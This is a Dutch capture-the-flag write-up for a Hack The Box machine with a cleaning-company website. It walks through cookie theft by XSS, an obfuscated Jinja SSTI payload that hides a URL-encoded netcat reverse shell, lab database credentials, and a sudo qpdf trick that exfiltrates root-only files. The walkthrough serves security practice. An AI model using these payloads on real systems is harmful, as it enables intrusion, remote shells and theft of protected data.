#import "/template.typ": article

#document(
  "/writeups/iclean.html",
  title: "Browsed",
  date: datetime(year: 2024, month: 4, day: 19),
  keywords: ("linux", "medium"),
)[
  #show: article

  Eerste gezicht lijkt het een company-website voor een schoonmaak bedrijf. Er
  zijn wel wat mogelijke usernames uit de info te halen maar het interessants
  zijn de volgende gevonden URL's:

  Interessante links:

  - capiclean.htb/login
    - Geeft een login page terug
  - capiclean.htb/quote
    - Een UI om een quote op te vragen
  - capiclean/dashboard
    - Gevonden met ffuf maar dit redirect terug naar de hoofdpagina

  == XSS/SSTI

  Dit leverde niks op, ik weet dat er python draait maar er is geen reflectie te
  vinden van de data.

  XSS Via het `/quote` endpoint leverde ook niks op.

  == Stuck

  Nadat ik een tijdje vastzat besloten naar een writeup te kijken. Daar zeggen
  ze dat de exploit wel via XSS gaat via het `/quote` endpoint. Een machine
  reset later en de XSS die ik eerder probeerde werkt nu wel :/

  Met XSS heb ik een cookie gekregen:

  ```
  c2Vzc2lvbj1leUp5YjJ4bElqb2lNakV5TXpKbU1qazNZVFUzWVRWaE56UXpPRGswWVRCbE5HRTRNREZtWXpNaWZRLlppSllqUS51WDVqaFhMOHdKVERDN0x6RlpmUS01ejRsTGc=

  # Vertaalt
  session=eyJyb2xlIjoiMjEyMzJmMjk3YTU3YTVhNzQzODk0YTBlNGE4MDFmYzMifQ.ZiJYjQ.uX5jhXL8wJTDC7LzFZfQ-5z4lLg
  ```

  == /dashboard

  Met de cookie kan ik nu wel bij `/dashboard` waar het volgende te zien is:

  - Invoice generator
    - Hiermee zijn invoices te maken
  - QR code generator
    - Komt een QR-code op terug die linkt naar `/QRInvoice/invoice_{id}.html`
      - Deze url gooit een 500 als je een ander, niet bestaand, id meegeeft
    - Invoice ID is te achterhalen met de invoice generator
  - Edit services
    - Hier zijn services aan te passen maar alleen de description

  De `qr_link` param is wel interessant, dit lijkt calls te maken maar alleen
  als de URL begint met `capiclean.htb`?! Op goed geluk een `{{ 7*6 }}` ingezet
  en dit toont weliswaar geen plaatje maar wel `42` en niet `{{7*6}}`. We hebben
  hier dus een SSTI te pakken.

  = Foothold

  Na prutsen uiteindelijk een werkende payload gevonden:

  ```
  invoice_id=123&form_type=scannable_invoice&qr_link={{request|attr("application")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fimport\x5f\x5f")("os")|attr("popen")("%72%6d%20%2f%74%6d%70%2f%66%3b%6d%6b%66%69%66%6f%20%2f%74%6d%70%2f%66%3b%63%61%74%20%2f%74%6d%70%2f%66%7c%62%61%73%68%20%2d%69%20%32%3e%26%31%7c%6e%63%20%31%30%2e%31%30%2e%31%34%2e%37%35%20%39%30%30%31%20%3e%2f%74%6d%70%2f%66")|attr("read")()}}
  ```

  Eenmaal op de server vind ik een `mysql` user en er is dus waarschijnlijk ook
  een DB. Kijkend in `app.py` vind ik de volgende gegevens:

  ```
  user: iclean
  password: pxCsmnGLckUb
  database: capiclean
  ```

  In de database waren twee users te vinden inclusief een gehasht wachtwoord.
  Van `consuela` kon ik het wachtwoord kraken en dit wachtwoord is ook te
  gebruiken voor SSH.

  = PrivEsc

  Met `sudo -l` is te zien dat `consuela` `qpdf` mag draaien als root.
  Rondzoeken en ik zie geen optie om commands via `qpdf` te runnen maar het is
  wel mogelijk om bestanden als attachment toe te voegen via `qpdf`.

  ```bash
  sudo /usr/bin/qpdf --empty root.pdf --add-attachment /root/root.txt --;
  ```

  Hiermee heb ik een PDF met daarin de root flag als attachment. Deze PDF lokaal
  opgehaald zodat het wat makkelijker uit te lezen is.
]
